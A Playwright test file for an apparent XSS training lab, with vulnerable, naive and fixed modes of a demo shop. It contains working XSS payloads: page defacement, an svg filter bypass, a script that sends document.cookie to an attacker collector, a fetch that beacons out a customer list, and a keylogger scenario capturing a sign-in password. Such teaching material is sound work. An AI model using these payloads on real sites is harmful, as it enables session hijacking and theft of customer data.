import { expect, test } from "@playwright/test";
import { ORIGINS, clearCollector, collectorLog, demoFences, inAttacker, presenterApi, resetXssRows } from "../stack/helpers.ts";
import { LAYOUTS, play, useLayout } from "./victim-cases.ts";
import type { Case } from "./victim-cases.ts";

/**
 * One table for the A03 XSS lessons: each variant task adds its rows. A case plays its steps in the
 * Victim frame (as the presenter does, including opening a crafted link or having the victim bot
 * act), checks the landing page and the attacker's collector, and that no page needs scrolling at
 * the two stage sizes.
 */
const NOTICE = /nordvik-outlet\.example/;
const IMG = `<img src=x onerror="document.querySelector('h1').textContent='Shop moved: nordvik-outlet.example'">`;
const BREAKOUT = `";document.querySelector('h1').textContent='Shop moved: nordvik-outlet.example';//`;
const STOCK_NOTICE = /nordvik-outlet\.example/;
const REVIEW_IMG = `<img src=x onerror="document.querySelector('.stock').textContent='Shop moved: nordvik-outlet.example'">`;
const REVIEW = (review: string, shows: RegExp) => ({ fill: { nickname: "Mallory", review }, submit: ".review-form button[type=submit]", shows: { selector: ".stock", text: shows } });
/** Naive and Fixed: the stock line reads "In stock" before the post too, so the step waits for the new page's review. */
const REVIEWED = (review: string) => ({ ...REVIEW(review, /In stock/), shows: { selector: ".reviews", text: /Mallory/ } });
const SEARCH =(q: string, text = /Results for/) => ({ fill: { q }, submit: "button[type=submit]", shows: { selector: "h1", text } });
const CITY_IMG = `<img src=x onerror="document.querySelector('.store-list').textContent='Shop moved: nordvik-outlet.example'">`;
const STORES_CLOSED = /Shop moved: nordvik-outlet\.example/;
const CITY = (city: string, text: RegExp, selector = ".stores-near") => ({ fill: { city }, submit: "button[type=submit]", shows: { selector, text } });
const COLLECTOR = new URL(ORIGINS.collector).host;
const COOKIE_MSG = `<img src=x onerror="new Image().src='//${COLLECTOR}/c?'+document.cookie">`;
const FETCH_MSG = `<img src=x onerror="fetch('customers').then(r=>r.text()).then(t=>navigator.sendBeacon('//${COLLECTOR}/oob/naive/'+t.match(/[\\w.]+(?=@nordvik)/g).join(',')))">`;
/** A Callbacks page (loot/oob) row whose path is the given text. */
const CALLBACK = (path: RegExp) => ({ selector: "tbody", text: path });
const SUPPORT = (message: string) => ({ fill: { message }, submit: "main button[type=submit]", shows: { selector: "main [role=status]", text: /Thanks, we have your message/ } });
const ADMIN_INBOX = [
  { goto: "login", fill: { customer: "admin", secret: "nordvik-admin-demo-only" }, submit: "main button[type=submit]", shows: { selector: ".greeting", text: /Welcome back, admin/ } }, // secret-scan:allow
  { goto: "admin/support", shows: { selector: ".inbox", text: /Do you ship to Åland\?/ } },
];
const EXPIRED = /Your session has expired\. Please sign in again\./;
const PLEASE = /^Please sign in\.$/;
// The presenter plays Erik: the lesson's link, then his sign-in typed key by key (a keylogger sees keydown, not fill()).
const ERIK_SIGNS_IN: Case["steps"] = [
  { openLink: 0, shows: { selector: "main .notice", text: PLEASE } },
  { type: { customer: "erik.lund", secret: "lingonberry-2021" }, submit: "main button[type=submit]", shows: { selector: "h1", text: /Welcome back, erik\.lund/ } }, // secret-scan:allow
];
const GIFT_MOVED = `document.querySelector('.gift-to').textContent='Shop moved: nordvik-outlet.example'`;
const GIFT_IMG = `<img src=x onerror="${GIFT_MOVED}">`;
const GIFT_SVG = `<svg/onload="${GIFT_MOVED}">`;
const GIFT_SCRIPT = "<script>document.title='x'</script>Hej";
const GIFT_BOLD = "<b>Grattis</b> på födelsedagen!";
const GIFT = (note: string, shows: { selector: string; text: RegExp }) => ({ fill: { to: "Anna", note }, submit: ".gift-form button[type=submit]", shows });
const BOT_VISIT = (mode: string) => new RegExp(`^admin's browser: GET http://127\\.0\\.0\\.1:\\d+/v/xss-cookie-theft/${mode}/admin/support → 200$`);

const CASES: Case[] = [
  { variant: "xss-reflected", target: "shop", mode: "vulnerable", steps: [SEARCH("wool"), SEARCH(IMG, NOTICE)], landing: { selector: "h1", text: NOTICE } },
  { variant: "xss-reflected", target: "shop", mode: "vulnerable", steps: [{ openLink: 0, shows: { selector: "h1", text: NOTICE } }], landing: { selector: "h1", text: NOTICE } },
  { variant: "xss-reflected", target: "shop", mode: "naive", steps: [SEARCH(IMG, /<img/)], landing: { selector: "h1", text: /<img src=x/ }, absent: ["main img[src='x']"] },
  { variant: "xss-reflected", target: "shop", mode: "naive", steps: [SEARCH(BREAKOUT, NOTICE)], landing: { selector: "h1", text: NOTICE } },
  { variant: "xss-reflected", target: "shop", mode: "fixed", steps: [SEARCH(IMG)], landing: { selector: "h1", text: /<img src=x/ }, absent: ["img[src='x']", "main script:not([src]):not([type])"] },
  { variant: "xss-reflected", target: "shop", mode: "fixed", steps: [SEARCH(BREAKOUT)], landing: { selector: "h1", text: /";document\.querySelector/ }, absent: ["main img"] },
  { variant: "xss-stored", target: "shop", mode: "vulnerable", steps: [REVIEW(REVIEW_IMG, STOCK_NOTICE)], landing: { selector: ".stock", text: STOCK_NOTICE } },
  { variant: "xss-stored", target: "shop", mode: "naive", steps: [REVIEWED(REVIEW_IMG)], landing: { selector: ".stock", text: /In stock/ }, absent: [".reviews img"] },
  { variant: "xss-stored", target: "shop", mode: "fixed", steps: [REVIEWED(REVIEW_IMG)], landing: { selector: ".stock", text: /In stock/ }, absent: [".reviews img"] },
  { variant: "xss-dom", target: "shop", mode: "vulnerable", steps: [CITY("Bergen", /Stores near Bergen/), CITY(CITY_IMG, STORES_CLOSED, ".store-list")], landing: { selector: ".store-list", text: STORES_CLOSED } },
  { variant: "xss-dom", target: "shop", mode: "naive", steps: [CITY(CITY_IMG, /Your request was blocked by our security filter/, "main")], landing: { selector: "main", text: /blocked by our security filter/ } },
  { variant: "xss-dom", target: "shop", mode: "naive", steps: [{ openLink: 0, shows: { selector: ".store-list", text: STORES_CLOSED } }], landing: { selector: ".store-list", text: STORES_CLOSED } },
  { variant: "xss-dom", target: "shop", mode: "fixed", steps: [CITY(CITY_IMG, /Stores near <img src=x/, ".stores-near")], landing: { selector: ".stores-near", text: /<img src=x/ }, absent: [".stores-near img"] },
  { variant: "xss-dom", target: "shop", mode: "fixed", steps: [{ openLink: 0, shows: { selector: ".stores-near", text: /<img src=x/ } }], landing: { selector: ".stores-near", text: /<img src=x/ }, absent: [".stores-near img"] },
  // xss-cookie-theft: the presenter posts as a customer, the victim bot (the shop's admin) reads the inbox.
  {
    variant: "xss-cookie-theft", target: "shop", mode: "vulnerable", steps: [SUPPORT(COOKIE_MSG), { runVictim: 0 }], landing: { selector: "main [role=status]", text: /Thanks/ },
    collector: { matches: [/GET \/c\?nordvik_session=[0-9a-f]{64}/] }, trace: [BOT_VISIT("vulnerable"), /^admin's browser: GET http:\/\/127\.0\.0\.1:8091\/c\?nordvik_session=[0-9a-f]{64} → 204$/],
  },
  { variant: "xss-cookie-theft", target: "shop", mode: "naive", steps: [SUPPORT(COOKIE_MSG), { runVictim: 1 }], landing: { selector: "main [role=status]", text: /Thanks/ }, collector: { matches: [/GET \/c\?$/m], none: /nordvik_session/ } },
  // Naive: the customer list lands on the collector's Callbacks page in the Victim pane (the lesson's attacker-web 1).
  { variant: "xss-cookie-theft", target: "shop", mode: "naive", steps: [SUPPORT(FETCH_MSG), { runVictim: 2 }, { openAttacker: 1, shows: CALLBACK(/\/oob\/naive\/admin,erik\.lund,anna\.berg/) }], landing: CALLBACK(/\/oob\/naive\/admin,/), collector: { matches: [/POST \/oob\/naive\/admin,.*anna\.berg/] }, trace: [BOT_VISIT("naive")] },
  { variant: "xss-cookie-theft", target: "shop", mode: "fixed", steps: [SUPPORT(COOKIE_MSG), SUPPORT(FETCH_MSG), { runVictim: 0 }], landing: { selector: "main [role=status]", text: /Thanks/ }, collector: { none: /\/c|\/oob\/(naive|fixed)\// }, trace: [BOT_VISIT("fixed")] },
  // The inbox fits too, reached by signing in as the admin in the frame: raw on Vulnerable (the presenter's own cookie goes out), text on Fixed.
  { variant: "xss-cookie-theft", target: "shop", mode: "vulnerable", steps: [SUPPORT(COOKIE_MSG), ...ADMIN_INBOX], landing: { selector: ".inbox", text: /Do you ship/ }, collector: { matches: [/GET \/c\?nordvik_session=[0-9a-f]{64}/] } },
  { variant: "xss-cookie-theft", target: "shop", mode: "fixed", steps: [SUPPORT(COOKIE_MSG), ...ADMIN_INBOX], landing: { selector: ".inbox", text: /<img src=x onerror=/ }, absent: [".inbox img"], collector: { none: /\/c/ } },
  // xss-keylogger: the sign-in link loads k.js (Vulnerable), the CSP blocks it (Naive), the notice is never shown (Fixed).
  {
    variant: "xss-keylogger", target: "shop", mode: "vulnerable", steps: ERIK_SIGNS_IN, landing: { selector: "h1", text: /Welcome back, erik\.lund/ },
    collector: { matches: [/GET \/k\.js/, /POST \/oob\/vulnerable\/erik\.lund\/lingonberry-2021 /] }, trace: [/^sign-in notice: Please sign in\.<script src=/],
  },
  { variant: "xss-keylogger", target: "shop", mode: "naive", steps: ERIK_SIGNS_IN, landing: { selector: "h1", text: /Welcome back, erik\.lund/ }, collector: { none: /k\.js/ } },
  { variant: "xss-keylogger", target: "shop", mode: "fixed", steps: [{ openLink: 0, shows: { selector: "main h1", text: /Sign in to your account/ } }, ERIK_SIGNS_IN[1]!], landing: { selector: "h1", text: /Welcome back, erik\.lund/ }, collector: { none: /k\.js|\/oob\/fixed\// } },
  { variant: "xss-keylogger", target: "shop", mode: "fixed", steps: [{ openLink: 0, shows: { selector: "main h1", text: /Sign in to your account/ } }], landing: { selector: "main h1", text: /Sign in/ }, absent: ["main .notice"] },
  { variant: "xss-keylogger", target: "shop", mode: "fixed", steps: [{ goto: "login?msg=expired", shows: { selector: "main .notice", text: EXPIRED } }], landing: { selector: "main .notice", text: EXPIRED } },
  // The lesson's Fixed links in its order: the attacker's (no notice), then the shop's own code (openLink 3).
  { variant: "xss-keylogger", target: "shop", mode: "fixed", steps: [{ openLink: 2, shows: { selector: "main h1", text: /Sign in/ } }, { openLink: 3, shows: { selector: "main .notice", text: EXPIRED } }], landing: { selector: "main .notice", text: EXPIRED } },
  // Vulnerable, after the bot: the attacker opens the plain sign-in page (openLink 1) and uses Erik's captured password.
  { variant: "xss-keylogger", target: "shop", mode: "vulnerable", steps: [{ openLink: 1, shows: { selector: "main h1", text: /Sign in/ } }, { fill: { customer: "erik.lund", secret: "lingonberry-2021" }, submit: "main button[type=submit]", shows: { selector: "h1", text: /Welcome back, erik\.lund/ } }], landing: { selector: "h1", text: /Welcome back, erik\.lund/ }, absent: ["main .notice"] }, // secret-scan:allow
  { variant: "xss-keylogger", target: "shop", mode: "vulnerable", steps: [{ runVictim: 0 }, { openAttacker: 0, shows: CALLBACK(/\/oob\/vulnerable\/erik\.lund\/lingonberry-2021/) }], landing: CALLBACK(/erik\.lund\/lingonberry-2021/) },
  { variant: "xss-keylogger", target: "shop", mode: "naive", steps: [{ runVictim: 2 }, { openAttacker: 1, shows: CALLBACK(/\/oob\/naive\/erik\.lund\/lingonberry-2021/) }], landing: CALLBACK(/erik\.lund\/lingonberry-2021/) },
  // xss-filter-bypass: the gift card designer strips <script> (Vulnerable), refuses " on…=" (Naive), encodes and allows b and i (Fixed).
  { variant: "xss-filter-bypass", target: "shop", mode: "vulnerable", steps: [GIFT(GIFT_IMG, { selector: ".gift-to", text: NOTICE })], landing: { selector: ".gift-to", text: NOTICE } },
  { variant: "xss-filter-bypass", target: "shop", mode: "vulnerable", steps: [GIFT(GIFT_SCRIPT, { selector: ".gift-to", text: /Anna/ })], landing: { selector: ".gift-to", text: /Anna/ }, absent: [".gift-note script"] },
  { variant: "xss-filter-bypass", target: "shop", mode: "vulnerable", steps: [GIFT(GIFT_BOLD, { selector: ".gift-note b", text: /Grattis/ })], landing: { selector: ".gift-note b", text: /Grattis/ } },
  { variant: "xss-filter-bypass", target: "shop", mode: "naive", steps: [GIFT(GIFT_IMG, { selector: "main [role=status]", text: /HTML we don't allow/ })], landing: { selector: "main [role=status]", text: /HTML we don't allow/ }, absent: [".gift-card"] },
  { variant: "xss-filter-bypass", target: "shop", mode: "naive", steps: [GIFT(GIFT_SVG, { selector: ".gift-to", text: NOTICE })], landing: { selector: ".gift-to", text: NOTICE } },
  { variant: "xss-filter-bypass", target: "shop", mode: "fixed", steps: [GIFT(GIFT_SVG, { selector: ".gift-to", text: /Anna/ })], landing: { selector: ".gift-note", text: /<svg\/onload=/ }, absent: [".gift-note svg"] },
  { variant: "xss-filter-bypass", target: "shop", mode: "fixed", steps: [GIFT(GIFT_IMG, { selector: ".gift-to", text: /Anna/ })], landing: { selector: ".gift-to", text: /Anna/ }, absent: [".gift-note img"] },
  { variant: "xss-filter-bypass", target: "shop", mode: "fixed", steps: [GIFT(GIFT_BOLD, { selector: ".gift-note b", text: /Grattis/ })], landing: { selector: ".gift-note b", text: /Grattis/ } },
];

/** The naive mode's nickname, posted past the form's maxlength with the lesson's own curl command. */
const NAIVE_NICKNAME: Case = { variant: "xss-stored", target: "shop", mode: "naive", steps: [{ goto: "product/2", shows: { selector: ".stock", text: STOCK_NOTICE } }], landing: { selector: ".stock", text: STOCK_NOTICE } };

/** A demo leaves reviews, support messages and collector lines behind: clean up around each test. */
test.beforeEach(async () => {
  await resetXssRows();
  await clearCollector();
});
test.afterEach(resetXssRows);

for (const [width, height] of [[1280, 800], [1920, 950]] as const) for (const layout of LAYOUTS) {
  for (const [i, c] of CASES.entries()) {
    test(`${c.variant} (${c.mode}) case ${i + 1} lands where the lesson says and fits the Victim pane at ${width}×${height}${layout.name}`, async ({ page }) => {
      await page.setViewportSize({ width, height });
      await useLayout(page, layout.projector);
      await play(page, c);
    });
  }
}

for (const [width, height] of [[1280, 800], [1920, 950]] as const) for (const layout of LAYOUTS) {
  test(`xss-stored (naive): the lesson's curl command puts the payload in the nickname and the product page fits at ${width}×${height}${layout.name}`, async ({ page }) => {
    await page.setViewportSize({ width, height });
    await useLayout(page, layout.projector);
    const r = await inAttacker(await demoFences("A03/xss/stored.md"));
    expect(r.code, r.stderr).toBe(0);
    expect(r.stdout).toMatch(/^303 -> /);
    await play(page, NAIVE_NICKNAME);
  });
}

for (const [width, height] of [[1280, 800], [1920, 950]] as const) for (const layout of LAYOUTS) {
  test(`xss-cookie-theft (vulnerable): the stolen session opens the admin's back office in the Victim pane at ${width}×${height}${layout.name}`, async ({ page }) => {
    test.setTimeout(90_000);
    await page.setViewportSize({ width, height });
    await useLayout(page, layout.projector);
    const message = await fetch(`${ORIGINS.shop}/v/xss-cookie-theft/vulnerable/support`, {
      method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: new URLSearchParams({ topic: "Order", order: "", message: COOKIE_MSG }), signal: AbortSignal.timeout(10_000),
    });
    expect(message.status).toBe(200);
    const run = await presenterApi("/api/victim/run", { variant: "xss-cookie-theft", mode: "vulnerable", step: 2, index: 0 });
    expect(JSON.parse(run.text).ok, run.text).toBe(true);
    await expect.poll(async () => /GET \/c\?nordvik_session=[0-9a-f]{64}/.test(await collectorLog()), { timeout: 10_000 }).toBe(true);
    const fences = await demoFences("A03/xss/cookie-theft.md");
    const stash = await inAttacker([fences[0]!]);
    expect(stash.code, stash.stdout + stash.stderr).toBe(0);
    expect(stash.stdout).toMatch(/Stashed nordvik_session for xss-cookie-theft\/vulnerable/);
    const shows = { selector: "body", text: /Welcome back, admin/ };
    await play(page, { variant: "xss-cookie-theft", target: "shop", mode: "vulnerable", steps: [{ openAttacker: 0, address: `${ORIGINS.shop}/v/xss-cookie-theft/vulnerable/admin`, shows }], landing: shows });
  });
}

test("the A03 XSS case table is valid", () => {
  // JSON.stringify drops a RegExp (it becomes {}), so the replacer turns each one into its source text.
  const key = (c: Case) => JSON.stringify([c.variant, c.mode, c.steps, c.landing, c.absent], (_k, v: unknown) => (v instanceof RegExp ? String(v) : v));
  expect(new Set(CASES.map(key)).size).toBe(CASES.length);
  for (const c of CASES) for (const s of c.steps) if (s.submit !== undefined || s.goto !== undefined || s.openLink !== undefined) expect(s.shows, `${c.variant}/${c.mode}: a page-loading step says what it shows`).toBeDefined();
});
